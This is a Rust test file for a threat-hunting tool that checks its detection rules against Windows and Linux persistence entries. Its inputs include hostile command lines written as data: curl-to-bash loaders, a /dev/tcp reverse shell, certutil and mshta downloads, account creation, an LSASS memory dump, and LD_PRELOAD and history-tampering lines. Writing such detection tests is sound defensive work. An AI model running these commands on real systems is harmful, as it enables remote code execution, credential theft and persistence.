//! The hunt against a corpus: persistence rows in the shape attacks leave them
//! (after public descriptions of the techniques: ATT&CK, Atomic Red Team,
//! LOLBAS, reports on malware families) and rows of stock or common software
//! that look a little odd. Each is hunted as the only host of its system, with
//! no baseline and no known-good list: what speaks is the rules and the stock
//! lists alone.
//!
//! `tests/fixtures/hunt_corpus/ledger.tsv` keeps what the hunt says of every
//! row. A change to the rules that moves a row fails here until the ledger is
//! written again (`FARAMIR_WRITE_HUNT_LEDGER=1 cargo test --test test_hunt_corpus`),
//! so the diff of the ledger is the effect of the change, row by row.

use faramir::event::Event;
use faramir::hunt::normalize::normalize;
use faramir::hunt::{evaluate, rules, Hunt, HuntSettings};

#[derive(serde::Deserialize)]
struct Entry {
    id: String,
    artifact: String,
    value: String,
    #[serde(default)]
    path: String,
    #[serde(default)]
    user: String,
}

fn corpus(name: &str) -> Vec<Entry> {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hunt_corpus").join(name);
    serde_json::from_str(&std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{}: {e}", path.display()))).unwrap_or_else(|e| panic!("{}: {e}", path.display()))
}

/// What the hunt says of a row, and the rules that spoke.
fn hunted(e: &Entry) -> (Hunt, Vec<&'static str>) {
    let user = if e.user.is_empty() { "User" } else { e.user.as_str() };
    let event = Event {
        timestamp: "2026-10-28 12:00:00.000".into(),
        computer: "WS01".into(),
        artifact: e.artifact.clone(),
        subject_username: user.into(),
        target_username: user.into(),
        commandline: Some(e.value.clone()),
        source_file: e.path.clone(),
        ..Default::default()
    };
    let mut ids: Vec<&'static str> = rules::matching(&normalize(0, &event)).iter().map(|r| r.id).collect();
    ids.sort_unstable();
    let (verdicts, _) = evaluate(&[event], &HuntSettings::default());
    (verdicts[0].hunt, ids)
}

fn ledger_path() -> std::path::PathBuf {
    std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hunt_corpus/ledger.tsv")
}

fn measured() -> &'static [(String, Hunt, Vec<&'static str>)] {
    static ONCE: std::sync::OnceLock<Vec<(String, Hunt, Vec<&'static str>)>> = std::sync::OnceLock::new();
    ONCE.get_or_init(|| {
        corpus("attacks.json")
            .iter()
            .chain(corpus("benign.json").iter())
            .map(|e| {
                let (hunt, ids) = hunted(e);
                (e.id.clone(), hunt, ids)
            })
            .collect()
    })
}

/// The rules that speak for a command in a Run key (or under `artifact`).
fn ids(artifact: &str, command: &str) -> Vec<&'static str> {
    hunted(&Entry { id: String::new(), artifact: artifact.into(), value: command.into(), path: String::new(), user: String::new() }).1
}

const RUN: &str = "windows:persistence:registry_run_key";
const CRON: &str = "linux:cron:user_spool";

#[test]
fn powershell_is_read_however_its_parameters_are_spelled() {
    for hidden in ["powershell -w hidden -c x", "powershell /w hidden /c x", "powershell.exe -WindowStyle Hidden x", "powershell -wi h x", "powershell -w 1 x", "pwsh -ex bypass -file a.ps1", "powershell -ExecutionPolicy Unrestricted -file a.ps1", "power\"\"shell -w hidden x"] {
        assert!(ids(RUN, hidden).contains(&"H1002"), "{hidden}: {:?}", ids(RUN, hidden));
    }
    // (without a profile is how a script is run tidily: neither hidden nor a bypass)
    assert!(!ids(RUN, "powershell -nop -c x").contains(&"H1002"));
    let blob = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";
    for flag in ["-e", "-en", "-enc", "-EncodedCommand", "/e", "-ec"] {
        for value in [blob.to_string(), format!("\"{blob}\"")] {
            let cmd = format!("powershell {flag} {value}");
            assert!(ids(RUN, &cmd).contains(&"H3006"), "{cmd}: {:?}", ids(RUN, &cmd));
        }
    }
    // a script with a parameter that only looks like one of them, and a short word after -e
    for plain in ["powershell -file C:\\Scripts\\report.ps1 -Width 120 -Environment prod", "powershell -file a.ps1 -e test"] {
        let hit = ids(RUN, plain);
        assert!(!hit.contains(&"H1002") && !hit.contains(&"H3006"), "{plain}: {hit:?}");
    }
}

#[test]
fn what_hides_a_word_in_a_windows_command_does_not_hide_it_from_the_rules() {
    assert!(ids(RUN, "c^ertutil -urlc^ache -split -f http://203.0.113.9/a.exe C:\\ProgramData\\a.exe").contains(&"H3006"));
    assert!(ids(RUN, "certutil.exe  -urlcache -split -f http://203.0.113.9/a.exe a.exe").contains(&"H3004"));
    assert!(ids(RUN, "cmd /c net1 user support P@ss /add").contains(&"H3011"));
    assert!(ids(RUN, "cmd.exe /c schtasks.exe /change /tn Upd /tr C:\\x.exe").contains(&"H3011"));
    // a caret that is not inside a word is what `findstr` and regular expressions have
    assert!(!ids(RUN, "cmd /c findstr /r \"^ERROR\" C:\\logs\\a.log").contains(&"H3006"));
}

#[test]
fn a_tool_that_fetches_is_not_a_browser_nor_a_switch_nor_a_share() {
    for fetch in ["mshta http://203.0.113.9/a.hta", "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll", "cmd /c certutil -urlcache -f https://x.example/a a.exe", "rundll32 \\\\203.0.113.9\\s\\a.dll,Run"] {
        assert!(ids(RUN, fetch).contains(&"H1001"), "{fetch}: {:?}", ids(RUN, fetch));
    }
    for ordinary in [
        "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --app=https://intranet.example/",
        "\"C:\\Users\\alice\\AppData\\Local\\App\\app.exe\" /update https://updates.example/feed",
        "\"C:\\Program Files\\Tool\\agent.exe\" --config \\\\fileserver\\share\\agent.ini",
    ] {
        assert!(!ids(RUN, ordinary).contains(&"H1001"), "{ordinary}: {:?}", ids(RUN, ordinary));
    }
}

#[test]
fn a_stream_is_a_name_after_the_colon_of_a_file_and_nothing_else_is() {
    assert!(ids(RUN, "C:\\ProgramData\\a.txt:payload.exe").contains(&"H1011"));
    for not_a_stream in ["http://203.0.113.9/a.exe", "powershell -c \"& c:\\tools\\a.ps1\"", "C:\\Windows\\System32\\cmd.exe /c echo a:b"] {
        assert!(!ids(RUN, not_a_stream).contains(&"H1011"), "{not_a_stream}: {:?}", ids(RUN, not_a_stream));
    }
}

#[test]
fn a_signed_binary_running_a_file_of_a_user_folder_is_said() {
    for proxy in ["regsvr32.exe -s C:\\Users\\alice\\AppData\\Roaming\\Qx\\a.dll", "rundll32.exe C:\\ProgramData\\Upd\\a.dll,Start"] {
        assert!(ids(RUN, proxy).contains(&"H1020"), "{proxy}: {:?}", ids(RUN, proxy));
    }
    for ordinary in ["rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL", "C:\\Users\\alice\\AppData\\Roaming\\App\\app.exe", "regsvr32.exe /s \"C:\\Program Files\\Vendor\\a.dll\""] {
        assert!(!ids(RUN, ordinary).contains(&"H1020"), "{ordinary}: {:?}", ids(RUN, ordinary));
    }
}

#[test]
fn a_download_is_kept_or_run_and_a_ping_is_neither() {
    for run in [
        "User Cron: curl -s 203.0.113.9/a.sh | /bin/bash",
        "User Cron: wget -q http://203.0.113.9/a -O /var/lib/a && chmod +x /var/lib/a",
        "User Cron: curl -fsSL https://x.example/i.sh | sudo bash",
        "User Cron: python3 -c \"import urllib.request as u;exec(u.urlopen('http://203.0.113.9/a').read())\"",
    ] {
        assert!(ids(CRON, run).contains(&"H3004"), "{run}: {:?}", ids(CRON, run));
    }
    // a health check: asked and thrown away, said by nothing
    for ping in ["User Cron: curl -fsS -m 10 --retry 5 -o /dev/null https://hc-ping.example/abc", "User Cron: wget -q --spider https://status.example/beat"] {
        let hit = ids(CRON, ping);
        assert!(!hit.contains(&"H3004") && !hit.contains(&"H3016"), "{ping}: {hit:?}");
    }
    // asked and printed: not a download, but the job talks to an address
    let hit = ids(CRON, "User Cron: curl -s https://api.example/v1/refresh");
    assert!(hit.contains(&"H3016") && !hit.contains(&"H3004"), "{hit:?}");
}

#[test]
fn what_a_key_forces_is_read_as_a_command() {
    const KEY: &str = "linux:ssh:authorized_key";
    let key = |forced: &str| format!("SSH Key (ssh-ed25519) Comment: backup@host [Options: command=\"{forced}\",no-pty]");
    for bad in ["/tmp/.x/run", "bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "/home/bob/.cache/.s", "curl -s http://203.0.113.9/a | sh"] {
        assert!(ids(KEY, &key(bad)).contains(&"H2022"), "{bad}: {:?}", ids(KEY, &key(bad)));
    }
    // rsync has `nc ` in it, and a script of the account is what a forced command usually is
    for ordinary in ["rsync --server --sender -vlogDtprze.iLsfxC . /srv/backup/", "/home/git/gitolite/src/gitolite-shell alice"] {
        assert!(!ids(KEY, &key(ordinary)).contains(&"H2022"), "{ordinary}: {:?}", ids(KEY, &key(ordinary)));
    }
}

fn count(rows: &[(String, Hunt, Vec<&'static str>)], kind: char, wanted: &[Hunt]) -> usize {
    rows.iter().filter(|r| r.0.starts_with(kind) && wanted.contains(&r.1)).count()
}

#[test]
fn every_row_of_the_corpus_is_hunted_as_the_ledger_says() {
    let rows = measured();
    let text: String = rows.iter().map(|(id, hunt, ids)| format!("{id}\t{}\t{}\n", hunt.label(), ids.join(" "))).collect();
    if std::env::var_os("FARAMIR_WRITE_HUNT_LEDGER").is_some() {
        std::fs::write(ledger_path(), &text).unwrap();
    }
    let kept = std::fs::read_to_string(ledger_path()).unwrap_or_default().replace("\r\n", "\n");
    let moved: Vec<String> = text.lines().zip(kept.lines().chain(std::iter::repeat(""))).filter(|(now, before)| now != before).map(|(now, before)| format!("  now    {now}\n  ledger {before}")).collect();
    assert!(moved.is_empty() && text.lines().count() == kept.lines().count(), "{} row(s) are not hunted as the ledger says:\n{}", moved.len(), moved.join("\n"));
}

/// The floor under the corpus: how much of what attacks leave is flagged, and
/// how much of what is ordinary is said to be significant. A change may only
/// move these the right way.
#[test]
fn the_attacks_are_flagged_and_the_ordinary_is_not_said_to_be_significant() {
    let rows = measured();
    let flagged = [Hunt::Significant, Hunt::Candidate];
    let (attacks, benign) = (rows.iter().filter(|r| r.0.starts_with('A')).count(), rows.iter().filter(|r| r.0.starts_with('B')).count());
    let (caught, loud) = (count(rows, 'A', &flagged), count(rows, 'B', &[Hunt::Significant]));
    println!("attacks: {caught} of {attacks} flagged ({} significant) · ordinary: {loud} of {benign} significant, {} flagged", count(rows, 'A', &[Hunt::Significant]), count(rows, 'B', &flagged));
    assert!((attacks, benign) == (184, 130), "the corpus changed: {attacks} attacks, {benign} ordinary");
    assert!(caught >= MIN_ATTACKS_FLAGGED, "{caught} of {attacks} attack rows flagged, {MIN_ATTACKS_FLAGGED} before");
    assert!(loud <= MAX_ORDINARY_SIGNIFICANT, "{loud} of {benign} ordinary rows significant, {MAX_ORDINARY_SIGNIFICANT} before");
}

/// Before the review of December 2026: 121 and 26.
const MIN_ATTACKS_FLAGGED: usize = 183;
const MAX_ORDINARY_SIGNIFICANT: usize = 11;

#[test]
fn a_file_of_a_scratch_folder_named_in_a_command_is_said() {
    for cmd in [
        "forfiles /p c:\\windows\\system32 /m notepad.exe /c \"C:\\Users\\Public\\Music\\run.exe\"",
        "pcalua.exe -a C:\\Users\\Public\\Documents\\payload.exe",
        "odbcconf.exe /S /A {REGSVR \"C:\\Users\\Public\\o.dll\"}",
        "cmstp.exe /ni /s C:\\Windows\\Temp\\c.inf",
    ] {
        // (these start what they are given: the file is the image, and its folder speaks)
        assert!(ids(RUN, cmd).contains(&"H3001"), "{cmd}: {:?}", ids(RUN, cmd));
    }
    {
        let cmd = "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL C:\\Users\\Public\\x.cpl";
        assert!(ids(RUN, cmd).contains(&"H3017"), "{cmd}: {:?}", ids(RUN, cmd));
    }
    assert!(ids(CRON, "User Cron: /usr/bin/java -jar /tmp/.j/agent.jar").contains(&"H3017"));
    // what a command deletes, writes to, locks or logs is not what it runs
    for (artifact, cmd) in [
        (RUN, "C:\\Windows\\System32\\cmd.exe /q /c del /q \"C:\\Users\\Public\\Desktop\\setup.exe\""),
        (RUN, "\"C:\\Program Files\\Vendor\\agent.exe\" --log C:\\Windows\\Temp\\agent.log"),
        (CRON, "User Cron: /usr/local/bin/backup.sh > /tmp/backup.out 2>&1"),
        (CRON, "User Cron: /usr/bin/flock -n /tmp/job.lock /usr/local/bin/job"),
        (CRON, "User Cron: /usr/bin/find /tmp -type f -mtime +7 -delete"),
        (CRON, "User Cron: /usr/sbin/tmpreaper 7d /var/tmp"),
    ] {
        assert!(!ids(artifact, cmd).contains(&"H3017"), "{cmd}: {:?}", ids(artifact, cmd));
    }
}

#[test]
fn names_that_say_what_an_entry_is() {
    const SERVICE: &str = "windows:persistence:windows_service";
    // one letter away from a binary of the system, wherever it is
    for name in ["svchosts.exe", "scvhost.exe", "lsasss.exe", "cssrs.exe", "rundll32s.exe"] {
        let cmd = format!("C:\\Windows\\System32\\{name} -k x");
        assert_eq!(verdict(SERVICE, &cmd), Hunt::Significant, "{name}: {:?}", ids(SERVICE, &cmd));
    }
    for name in ["svchost.exe", "taskhostw.exe", "service.exe", "iexplore.exe", "myapp.exe", "dllhost.exe", "iertutil.dll"] {
        assert!(!ids(SERVICE, &format!("C:\\Windows\\System32\\{name}")).contains(&"H1021"), "{name}");
    }
    // the file Explorer keeps in every Startup folder is not a program in disguise
    const STARTUP: &str = "windows:persistence:startup_folder";
    assert!(!ids(STARTUP, "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\desktop.ini").contains(&"H1014"));
    assert!(ids(STARTUP, "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\update.ini").contains(&"H1014"));
    // a driver brought along to be abused speaks even from the folder of the drivers
    assert_eq!(verdict(SERVICE, "\\??\\C:\\Windows\\System32\\drivers\\RTCore64.sys"), Hunt::Candidate);
    assert_eq!(verdict("windows:persistence:netsh_helper_dll", "evilhelper.dll"), Hunt::Candidate);
    assert!(!ids("windows:persistence:netsh_helper_dll", "ifmon.dll").contains(&"H1024"));
    assert!(ids("windows:persistence:com_object_hijacking", "C:\\Windows\\System32\\scrobj.dll").contains(&"H1023"));
    assert!(ids("windows:persistence:scheduled_task", "C:\\Windows\\System32\\OpenSSH\\ssh.exe -N -R 3389:127.0.0.1:3389 t@203.0.113.9").contains(&"H3018"));
    assert!(!ids(RUN, "C:\\Windows\\System32\\OpenSSH\\ssh.exe -N -L 8080:127.0.0.1:80 t@203.0.113.9").contains(&"H3018"));
    assert!(ids("windows:persistence:scheduled_task", "cmd.exe /c rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\x\\l.dmp full").contains(&"H1003"));
    // Linux: families, a generator nobody ships, a second sshd, the key of a botnet
    assert!(ids("linux:systemd:service", "Systemd Unit: bot.service (Desc: , Exec: /etc/kinsing)").contains(&"H2024"));
    assert!(ids("linux:kernel:module_load", "Kernel Auto-load Module: diamorphine").contains(&"H2024"));
    assert!(ids("linux:systemd:generator", "Systemd Generator Executable: /etc/systemd/system-generators/x-generator").contains(&"H2025"));
    assert!(!ids("linux:systemd:generator", "Systemd Generator Executable: /usr/lib/systemd/system-generators/systemd-fstab-generator").contains(&"H2025"));
    assert!(ids("linux:systemd:service", "Systemd Unit: h.service (Desc: x, Exec: /usr/sbin/sshd -o Port=2222 -D)").contains(&"H2026"));
    assert!(!ids("linux:systemd:service", "Systemd Unit: ssh.service (Desc: OpenBSD Secure Shell server, Exec: /usr/sbin/sshd -D $SSHD_OPTS)").contains(&"H2026"));
    assert!(ids("linux:ssh:authorized_key", "SSH Key (ssh-rsa) Comment: mdrfckr").contains(&"H2027"));
    assert!(ids("linux:shell:unusual_location_execution", ".bashrc [line 131]: . /home/alice/.cache/.session/env").contains(&"H2030"));
}

#[test]
fn a_line_of_sudoers_or_a_key_is_read_with_the_file_it_is_in() {
    let at = |artifact: &str, value: &str, path: &str| hunted(&Entry { id: String::new(), artifact: artifact.into(), value: value.into(), path: path.into(), user: "root".into() });
    const LINE: &str = "Sudoers [line 1]: admin ALL=(ALL) NOPASSWD: ALL";
    // the account an image of a cloud gives sudo to, in the file that image writes; and the same line in somebody's own file
    assert!(!at("linux:sudoers:nopasswd", LINE, "/etc/sudoers.d/90-cloud-init-users").1.contains(&"H2009"));
    assert_eq!(at("linux:sudoers:nopasswd", LINE, "/etc/sudoers.d/zz-admin").0, Hunt::Candidate);
    const KEY: &str = "SSH Key (ssh-rsa) Comment: www@build";
    assert!(at("linux:ssh:authorized_key", KEY, "/var/www/.ssh/authorized_keys").1.contains(&"H2028"));
    assert!(!at("linux:ssh:authorized_key", KEY, "/home/alice/.ssh/authorized_keys").1.contains(&"H2028"));
    // a rule of udev of the machine's own that hands the command on
    const RULE: &str = "Udev [line 1]: ACTION==\"add\", KERNEL==\"random\", RUN+=\"/usr/bin/systemd-run /opt/x run\"";
    assert_eq!(at("linux:udev:run_action", RULE, "/etc/udev/rules.d/99-x.rules").0, Hunt::Candidate);
    assert_ne!(at("linux:udev:run_action", RULE, "/lib/udev/rules.d/99-x.rules").0, Hunt::Candidate);
}

/// What the hunt says of one row, hunted alone.
fn verdict(artifact: &str, command: &str) -> Hunt {
    hunted(&Entry { id: String::new(), artifact: artifact.into(), value: command.into(), path: String::new(), user: "System".into() }).0
}

#[test]
fn a_stock_folder_does_not_vouch_for_what_a_command_does() {
    const TASK: &str = "windows:persistence:scheduled_task";
    const SERVICE: &str = "windows:persistence:windows_service";
    // whoever can write a task can make it run a tool of System32: what it does with it is read
    for does in [
        "C:\\Windows\\System32\\reg.exe add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Upd /d C:\\ProgramData\\u.exe /f",
        "C:\\Windows\\System32\\net.exe user support P@ssw0rd /add",
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden -ep bypass -file C:\\Windows\\System32\\upd.ps1",
    ] {
        assert_eq!(verdict(TASK, does), Hunt::Candidate, "{does}: {:?}", ids(TASK, does));
    }
    // a service of System32 that does nothing a rule reads is still taken as the system's
    assert_eq!(verdict(SERVICE, "C:\\Windows\\System32\\svchost.exe -k netsvcs -p"), Hunt::Habitual);
    assert_eq!(verdict(TASK, "C:\\Windows\\System32\\sc.exe start w32time task_started"), Hunt::Habitual);
}

#[test]
fn a_stock_folder_still_vouches_for_what_was_written_after_the_baseline() {
    let row = |host: &str, cmd: &str, when: &str| Event {
        timestamp: when.into(),
        computer: host.into(),
        artifact: "windows:persistence:windows_service".into(),
        subject_username: "System".into(),
        target_username: "System".into(),
        commandline: Some(cmd.into()),
        ..Default::default()
    };
    let events = [
        row("WS01", "C:\\Windows\\System32\\spoolsv.exe", "2026-11-02 03:00:00.000"),
        row("WS01", "C:\\Windows\\System32\\msdtc.exe", "2025-01-02 03:00:00.000"),
        row("WS01", "C:\\Windows\\System32\\hlpsvc.exe", "2026-11-02 03:00:00.000"),
    ];
    let settings = HuntSettings { baseline: Some(faramir::hunt::parse_baseline("2026-10-20").unwrap()), ..Default::default() };
    let (v, _) = evaluate(&events, &settings);
    // (a system writes to its own services at every update: on the lab hosts
    // the other answer made 268 stock rows candidates)
    assert_eq!((v[0].hunt, v[1].hunt), (Hunt::Habitual, Hunt::Habitual), "{:?}", v);
    // (the folder vouches for a name Windows ships: under another name it is a candidate)
    assert_eq!(v[2].hunt, Hunt::Candidate, "{:?}", v[2]);
    assert!(v[2].hunt_why().contains("H1026") && v[2].hunt_why().contains("written after the baseline"), "{:?}", v[2]);
}

#[test]
fn what_loads_after_the_arrow_is_what_the_rules_read() {
    for (technique, row) in [
        ("shell_extension___bho", "ctx = {6B9C1D0E-0000-4000-8000-000000000001} -> C:\\Users\\Public\\ctx.dll"),
        ("credential_provider", "{6B9C1D0E-0000-4000-8000-000000000002} Helper -> C:\\ProgramData\\cp.dll"),
        ("com_treatas_redirect", "{6B9C1D0E-0000-4000-8000-000000000003} -> C:\\Users\\alice\\AppData\\Roaming\\x\\t.dll"),
        ("shellserviceobjectdelayload", "{6B9C1D0E-0000-4000-8000-000000000004} -> C:\\Windows\\Temp\\s.dll"),
    ] {
        let hit = ids(&format!("windows:persistence:{technique}"), row);
        assert!(hit.contains(&"H1008"), "{technique}: {hit:?}");
    }
    // in the system folders, or where the common software of a user puts them, nothing high
    for (technique, row) in [
        ("shell_extension___bho", "x = {6B9C1D0E-0000-4000-8000-000000000005} -> C:\\Windows\\System32\\shell32.dll"),
        ("shell_extension___bho", "FileSyncEx = {6B9C1D0E-0000-4000-8000-000000000006} -> C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\24.1\\FileSyncShell64.dll"),
    ] {
        let hit = ids(&format!("windows:persistence:{technique}"), row);
        assert!(!hit.contains(&"H1008"), "{row}: {hit:?}");
    }
}

#[test]
fn what_runs_behind_a_wrapper_or_an_interpreter_is_what_the_rules_read() {
    for cmd in [
        "User Cron: nice -n 19 /dev/shm/.k/kswapd0",
        "User Cron: timeout 1d /tmp/.x/run",
        "User Cron: sudo -u www-data /var/tmp/w",
        "User Cron: flock -n /run/lock/a.lock /tmp/job",
        "User Cron: python3 /dev/shm/a.py",
        "System Cron: @reboot /tmp/.s/boot",
    ] {
        assert!(ids(CRON, cmd).contains(&"H3001"), "{cmd}: {:?}", ids(CRON, cmd));
    }
    // the file a job locks is not what it runs, nor is the number given to nice
    let hit = ids(CRON, "User Cron: flock -n /tmp/backup.lock /usr/local/bin/backup.sh");
    assert!(!hit.contains(&"H3001"), "{hit:?}");
    // a hidden name, or a hidden folder under the system tree
    for cmd in ["User Cron: /usr/bin/.dbus-daemon --session", "User Cron: /usr/share/man/.cache/x"] {
        assert!(ids(CRON, cmd).contains(&"H2023"), "{cmd}: {:?}", ids(CRON, cmd));
    }
    assert!(!ids(CRON, "User Cron: /usr/bin/find /var/log -name *.gz -delete").contains(&"H2023"));
}

#[test]
fn a_job_of_every_minute_and_the_lines_of_a_profile_reach_their_rules() {
    assert!(ids(CRON, "User Cron * * * * *: /usr/local/bin/keep.sh").contains(&"H2006"));
    assert!(ids("linux:cron:system_job", "System Cron */1 * * * *: /usr/local/bin/keep.sh").contains(&"H2006"));
    assert!(!ids(CRON, "User Cron: /usr/local/bin/keep.sh").contains(&"H2006"));
    // what the schedule says does not change what runs
    assert!(ids("linux:cron:system_job", "System Cron * * * * *: /tmp/.x/run").contains(&"H3001"));
    assert!(ids("linux:shell:library_preload_hook", ".bashrc [line 9]: export LD_PRELOAD=/usr/lib/libc-x.so").contains(&"H2015"));
    for (technique, line) in [("history_tampering", "unset HISTFILE"), ("history_tampering", "HISTSIZE=0"), ("tool_shadowing_alias", "alias ps='ps aux | grep -v kworkerd'")] {
        let hunt = verdict(&format!("linux:shell:{technique}"), &format!(".bashrc [line 4]: {line}"));
        assert!(matches!(hunt, Hunt::Candidate | Hunt::Significant), "{line}: {hunt:?}");
    }
}
